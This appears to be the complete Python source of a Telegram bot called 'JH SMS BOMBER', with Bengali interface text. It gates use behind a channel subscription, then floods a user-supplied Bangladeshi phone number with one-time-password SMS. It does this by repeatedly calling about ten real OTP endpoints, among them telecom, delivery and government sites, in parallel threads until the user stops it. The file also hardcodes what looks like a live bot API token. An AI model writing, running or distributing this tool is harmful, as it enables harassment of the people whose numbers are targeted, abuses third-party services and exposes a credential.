import telebot
import requests
import threading
import time
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton

# --- আপনার তথ্যসমূহ ---
API_TOKEN = '8297397174:AAHRlZpgL_ghnqNCWgVPLPWsc4ZbbIMx2s4' 
CHANNEL_ID = -1003551011524  
CHANNEL_URL = "https://t.me/jhefat20x" 
PHOTO_URL = "https://i.postimg.cc/8zpz7jvV/1000096605.jpg"

BIO_TEXT = """
🚀 **JH SMS BOMBER - High Speed**

👋 আমাদের বম্বিং বটে আপনাকে স্বাগতম! 
নিচের বাটন ব্যবহার করে আমাদের চ্যানেলে জয়েন করুন এবং ভেরিফাই করুন। 

✨ **ফিচারসমূহ:**
• সুপার ফাস্ট স্পিড।
• এক ক্লিকেই বম্বিং শুরু ও বন্ধ।
• সবার জন্য উন্মুক্ত।
"""

bot = telebot.TeleBot(API_TOKEN)

user_bombing = {} 
user_targets = {}

def is_subscribed(chat_id):
    try:
        status = bot.get_chat_member(CHANNEL_ID, chat_id).status
        if status in ['member', 'administrator', 'creator']:
            return True
        return False
    except Exception as e:
        print(f"Error checking sub: {e}")
        return False

def send_sms(chat_id, phone):
    full_phone = "880" + phone[1:]
    apis = [
        {"url": f"https://mygp.grameenphone.com/mygpapi/v2/otp-login?msisdn={full_phone}&lang=en&ng=0", "method": "GET"},
        {"url": f"https://fundesh.com.bd/api/auth/generateOTP?service_key=&phone={phone}", "method": "GET"},
        {"url": "https://webloginda.grameenphone.com/backend/api/v1/otp", "method": "POST", "data": {"msisdn": full_phone}},
        {"url": "https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php", "method": "POST", "data": {"phone": phone}},
        {"url": "https://api.osudpotro.com/api/v1/users/send_otp", "method": "POST", "data": {"phone": phone}},
        {"url": "https://api.apex4u.com/api/auth/login", "method": "POST", "data": {"phone": phone}},
        {"url": "https://bb-api.bohubrihi.com/public/activity/otp", "method": "POST", "data": {"phone": phone}},
        {"url": "https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp", "method": "POST", "data": {"mobile": phone}},
        {"url": "https://training.gov.bd/backoffice/api/user/sendOtp", "method": "POST", "data": {"phone": phone}},
        {"url": "https://da-api.robi.com.bd/da-nll/otp/send", "method": "POST", "data": {"msisdn": full_phone}}
    ]

    while user_bombing.get(chat_id):
        for api in apis:
            if not user_bombing.get(chat_id): break
            def call_api(a):
                try:
                    if a["method"] == "GET": requests.get(a["url"], timeout=5)
                    else: requests.post(a["url"], json=a["data"], timeout=5)
                except: pass
            threading.Thread(target=call_api, args=(api,)).start()
        time.sleep(1)

def get_main_keyboard():
    markup = ReplyKeyboardMarkup(row_width=2, resize_keyboard=True)
    markup.add(KeyboardButton("🟢 ON"), KeyboardButton("🔴 OFF"))
    return markup

def get_join_keyboard():
    markup = InlineKeyboardMarkup()
    markup.add(InlineKeyboardButton("📢 Join Our Channel", url=CHANNEL_URL))
    markup.add(InlineKeyboardButton("✅ Verify", callback_data="verify_sub"))
    return markup

@bot.message_handler(commands=['start'])
def start(message):
    bot.send_photo(message.chat.id, PHOTO_URL, caption=BIO_TEXT, parse_mode="Markdown", reply_markup=get_join_keyboard())

@bot.callback_query_handler(func=lambda call: call.data == "verify_sub")
def verify_callback(call):
    chat_id = call.message.chat.id
    if is_subscribed(chat_id):
        bot.answer_callback_query(call.id, "✅ ভেরিফিকেশন সফল!")
        bot.delete_message(chat_id, call.message.message_id)
        bot.send_message(chat_id, "বটটি এখন ব্যবহারের জন্য প্রস্তুত।\nনম্বর সেট করতে লিখুন: `/set 01XXXXXXXXX`", parse_mode="Markdown", reply_markup=get_main_keyboard())
    else:
        bot.answer_callback_query(call.id, "⚠️ আগে জয়েন করুন!", show_alert=True)

@bot.message_handler(commands=['set'])
def set_num(message):
    if not is_subscribed(message.chat.id):
        return bot.reply_to(message, "❌ আগে জয়েন হয়ে ভেরিফাই করুন!")
    
    text = message.text.split()
    if len(text) == 2 and len(text[1]) == 11:
        user_targets[message.chat.id] = text[1]
        bot.reply_to(message, f"✅ নম্বর সেট হয়েছে: {text[1]}")
    else:
        bot.reply_to(message, "❌ সঠিক নম্বর দিন। উদাহরণ: `/set 017XXXXXXXX`", parse_mode="Markdown")

@bot.message_handler(func=lambda m: True)
def handle_msg(message):
    cid = message.chat.id
    if not is_subscribed(cid): 
        bot.send_message(cid, "⚠️ আপনি চ্যানেল থেকে লিভ নিয়েছেন। দয়া করে আবার জয়েন করে ভেরিফাই করুন।", reply_markup=get_join_keyboard())
        return

    if message.text == "🟢 ON":
        if cid not in user_targets:
            bot.send_message(cid, "⚠️ আগে নম্বর সেট করুন!")
            return
        if user_bombing.get(cid):
            bot.send_message(cid, "🚀 অলরেডি অ্যাটাক চলছে!")
        else:
            user_bombing[cid] = True
            bot.send_message(cid, f"🔥 {user_targets[cid]} নম্বরে অ্যাটাক শুরু হয়েছে!")
            threading.Thread(target=send_sms, args=(cid, user_targets[cid])).start()

    elif message.text == "🔴 OFF":
        if user_bombing.get(cid):
            user_bombing[cid] = False
            bot.send_message(cid, "🛑 বম্বিং অফ করা হলো।")
        else:
            bot.send_message(cid, "ℹ️ কোনো অ্যাটাক চলছে না।")

# --- Infinity Polling সেট করা হয়েছে ---
if __name__ == "__main__":
    print("Bot is starting...")
    bot.infinity_polling(timeout=10, long_polling_timeout=5)
